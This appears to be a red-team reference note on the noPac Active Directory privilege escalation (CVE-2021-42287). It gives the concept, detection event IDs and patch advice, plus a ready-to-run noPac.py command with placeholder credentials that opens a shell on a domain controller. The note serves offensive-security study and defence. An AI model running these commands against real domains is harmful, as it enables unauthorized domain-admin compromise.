---
note_id: AD-4B-04
title: "noPac (sAMAccountName spoofing)"
type: technique
phase: privesc
mitre: [T1558]
impact_tier: tier-0
state_modifying: true
tools: [impacket, rubeus, powermad]
canvas_node_id: 84aeb34c277f
tags: [active-directory, technique, phase/privesc, mitre/T1558, tier-0, state-modifying]
---

# noPac (sAMAccountName spoofing)

> [!warning] Operational Safety (State-Modifying)
> This technique modifies Active Directory state (ACLs, attributes, objects, or templates). Snapshot or record the original state before execution and restore it immediately after verification.

**MITRE:** `T1558`  |  **Phase:** `privesc`  |  **Tools:** `impacket`, `rubeus`, `powermad`
> **Detection:** 4769 showing sAMAccountName/dNSHostName spoofing.

---

### Affected object / attribute
**`sAMAccountName`** on a machine account + **KDC PAC validation**.

### Concept (deep)
See `cve-2021-42287.md`. Machine rename + KDC name re-lookup → **DC-equivalent ticket**.

### Commands
```bash
# ── Check MAQ and exploit ────────────────────────────────────────────
nxc ldap 10.10.10.5 -u lowpriv -p 'Password123!' -M maq
python3 noPac.py corp.local/lowpriv:'Password123!' \
  -dc-ip 10.10.10.5 -dc-host DC01.corp.local -shell
```

### Detection
**4741+4781** within minutes; **4768** for a machine name equal to a DC; patch.

---

## Connections
- **Parent MOC:** [[04b - Delegation, Kerberos & Machine Quota]]
- **Upstream / Prerequisites:** [[MachineAccountQuota abuse]] *(rename sAMAccountName)*
- **Tools Used:** [[impacket]], [[Rubeus]], [[Powermad]]
- **Visual Map:** [[AD.canvas]]
